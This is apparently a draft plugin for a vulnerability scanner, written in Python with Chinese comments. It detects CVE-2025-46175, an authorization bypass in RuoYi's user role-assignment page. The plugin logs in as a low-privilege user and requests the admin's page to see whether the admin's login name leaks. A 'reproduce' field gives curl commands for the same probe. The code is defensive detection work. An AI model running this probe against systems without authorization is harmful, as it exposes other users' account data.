# -*- coding: utf-8 -*-
"""'角色分配页数据权限绕过（authRole）'（'CVE-2025-46175'）—— plugin_factory 模板草稿（未审核，不进入 plugins/）。

判定权在引擎：本插件只返回三态 ScanResult，模型与模板不直接决定最终报告。
只读探测：登录低权账号后 GET 角色分配页，不与改角色/改密码等写接口交互。
"""
from __future__ import annotations

import re

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from config import settings
from core.http import join_url
from core.login_chain import isolated_auth_session
from core.lowpriv import resolve_surface_account
from lib.colors import no, ok
from lib.output import emit
from plugins.base import PluginBase

PERM_DENIED_MARKER = '没有权限访问用户数据'
FORM_MARKER = 'id="form-user-authRole"'
LOGIN_NAME_TAG_RE = re.compile(r'<input[^>]*name="loginName"[^>]*>', re.IGNORECASE)
LOGIN_NAME_VALUE_RE = re.compile(r'value="([^"]*)"')


class Cve202546175AuthRoleScopePlugin(PluginBase):
    """'角色分配页数据权限绕过（authRole）' 检测插件（plugin_factory 草稿）"""

    name = '角色分配页数据权限绕过（authRole）'
    cve = 'CVE-2025-46175'
    cve_published = '2025-11-26'
    source = 'NVD'
    severity = 'high'
    category = 'vuln'
    description = 'RuoYi <=4.8.0 的 GET /system/user/authRole/{userId} 缺少 checkUserDataScope 数据权限校验，持有 system:user:authRole 权限的普通账号可越权进入不可见用户的角色分配页并读取其登录名'
    fix = '升级到包含修复提交 f935b278 的 RuoYi 版本；或在 SysUserController.authRole 中、selectUserById 之前补 userService.checkUserDataScope(userId)'
    fix_detail = '【升级方案】升级 RuoYi 至包含 fix commit f935b2782f4237cdbcc13bdce76703e82c42f4fe 的版本\n【代码修复】SysUserController.authRole(GET) 在查询用户前调用 userService.checkUserDataScope(userId);\n【配置加固】收窄普通角色的数据范围（sys_role.data_scope），仅授予必需部门\n【WAF 规则】对 /system/user/authRole/ 路径的 userId 访问做越权审计与告警\n【合规】等保2.0 8.1.3 访问控制；OWASP A01:2021 失效的访问控制'
    reproduce = '# 1. 用「持有 system:user:authRole 权限但数据范围受限」的普通账号登录，取会话\ncurl -c c.txt -X POST \'http://target/login\' -H \'Content-Type: application/json\' -d \'{"username":"lowpriv","password":"***"}\'\n# 2. 请求不可见用户（示例 userId=1 为超管）的角色分配页\ncurl -b c.txt -i \'http://target/system/user/authRole/1\'\n# 预期（漏洞版）：页面渲染出目标用户登录名（admin）与角色分配表单\n# 预期（修复版）：页面提示「没有权限访问用户数据」'
    affected_versions = '<=4.8.0'
    cvss_vector = 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N'
    compliance = '等保2.0:8.1.3;OWASP:A01:2021'
    vuln_type = 'auth'
    requires_auth = False
    anonymous_probe = False
    path_scope = "api"
    supports_waf_bypass = False

    _TARGET_USER_ID = 1
    _ENDPOINT_TEMPLATE = '/system/user/authRole/{userId}'
    _LIST_PATH = '/system/user/list'
    _LIST_PAGE_SIZE = 100

    def verify(self, target, session):
        creds = resolve_surface_account(session)
        if not creds:
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                evidence="缺少低权账号，需 --surface-account user:pass 提供，无法判定越权",
                unknown_reason=UnknownReason.NO_LOWPRIV.value,
            )
        low_user, low_pass = creds
        with isolated_auth_session(
            target,
            low_user,
            low_pass,
            timeout=settings.RuoYiAuth.TIMEOUT,
            parent=session,
        ) as (isolated, ok_login, reason):
            return self._verify_authed(target, isolated, ok_login, reason, low_user)

    def _verify_authed(self, target, session, ok_login, reason, low_user):
        if not ok_login:
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                evidence=f"低权账号 {low_user} 登录失败：{reason}",
                unknown_reason=UnknownReason.AUTH_WALL.value,
            )
        visible = self._visible_user_ids(target, session)
        if visible is None:
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=join_url(target, self._LIST_PATH),
                evidence="登录成功但用户列表不可读，无法建立对照组基线，不予判定",
                unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
            )
        if not visible:
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=join_url(target, self._LIST_PATH),
                evidence="可见用户集合为空，无法建立对照组基线，不予判定",
                unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
            )
        target_id = self._TARGET_USER_ID
        if target_id in visible:
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                evidence=f"目标用户 userId={target_id} 对当前账号可见，无法构成越权场景",
                unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
            )
        control_id = sorted(visible)[0]
        control_url = join_url(target, self._ENDPOINT_TEMPLATE.format(userId=control_id))
        control_body = self._fetch_page(target, session, control_id)
        if control_body is None:
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=control_url,
                evidence="对照组请求失败，无法建立权限链路基线",
                unknown_reason=UnknownReason.UNREACHABLE.value,
            )
        if not self._rendered_login_name(control_body):
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=control_url,
                evidence=f"对照组（可见用户 userId={control_id}）未渲染角色分配页，链路不可信，不予判定",
                unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
            )
        test_url = join_url(target, self._ENDPOINT_TEMPLATE.format(userId=target_id))
        test_body = self._fetch_page(target, session, target_id)
        if test_body is None:
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=test_url,
                evidence="实验组请求失败，无法判定",
                unknown_reason=UnknownReason.UNREACHABLE.value,
            )
        if PERM_DENIED_MARKER in test_body:
            emit(no(f"不存在 {self.name}"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_SAFE,
                url=test_url,
                evidence=(
                    f"低权账号 {low_user} 访问不可见用户 userId={target_id} 的角色分配页被拒："
                    f"{PERM_DENIED_MARKER}"
                ),
                extra={
                    "method": "GET",
                    "path": self._ENDPOINT_TEMPLATE,
                    "negatives": ["checkUserDataScope_permission_denied"],
                },
            )
        leaked = self._rendered_login_name(test_body)
        if leaked:
            emit(ok(f"存在 {self.name}"))
            return ScanResult(
                kind="vuln",
                name=self.name,
                severity=self.severity,
                status=STATUS_CONFIRMED,
                url=test_url,
                evidence=(
                    f"低权账号 {low_user}（可见用户 {sorted(visible)}）越权渲染不可见用户 "
                    f"userId={target_id} 的角色分配页，泄露登录名 {leaked}"
                ),
                fix=self.fix,
                extra={
                    "method": "GET",
                    "path": self._ENDPOINT_TEMPLATE,
                    "vuln_type": self.vuln_type,
                    "plugin_name": "cve_2025_46175",
                },
            )
        return ScanResult(
            kind="info",
            name=self.name,
            status=STATUS_UNKNOWN,
            url=test_url,
            evidence="实验组响应既未拒绝也未渲染目标用户数据，形态不确定，不予判定",
            unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
        )

    def _visible_user_ids(self, target, session):
        try:
            resp = session.post(
                join_url(target, self._LIST_PATH),
                data={"pageNum": 1, "pageSize": self._LIST_PAGE_SIZE},
            )
            content_type = (resp.headers.get("Content-Type") or "").lower()
            if "application/json" not in content_type:
                return None
            body = resp.json()
            if not isinstance(body, dict):
                return None
            rows = body.get("rows") or []
            if not isinstance(rows, list):
                return None
            visible = set()
            for row in rows:
                if not isinstance(row, dict):
                    continue
                uid = str(row.get("userId", ""))
                if uid.isdigit():
                    visible.add(int(uid))
            return visible
        except Exception:
            return None

    def _fetch_page(self, target, session, user_id):
        try:
            resp = session.get(join_url(target, self._ENDPOINT_TEMPLATE.format(userId=user_id)))
            return resp.text or ""
        except Exception:
            return None

    @staticmethod
    def _rendered_login_name(body):
        text = body or ""
        if FORM_MARKER not in text:
            return ""
        tag = LOGIN_NAME_TAG_RE.search(text)
        if not tag:
            return ""
        match = LOGIN_NAME_VALUE_RE.search(tag.group(0))
        return (match.group(1) or "").strip() if match else ""
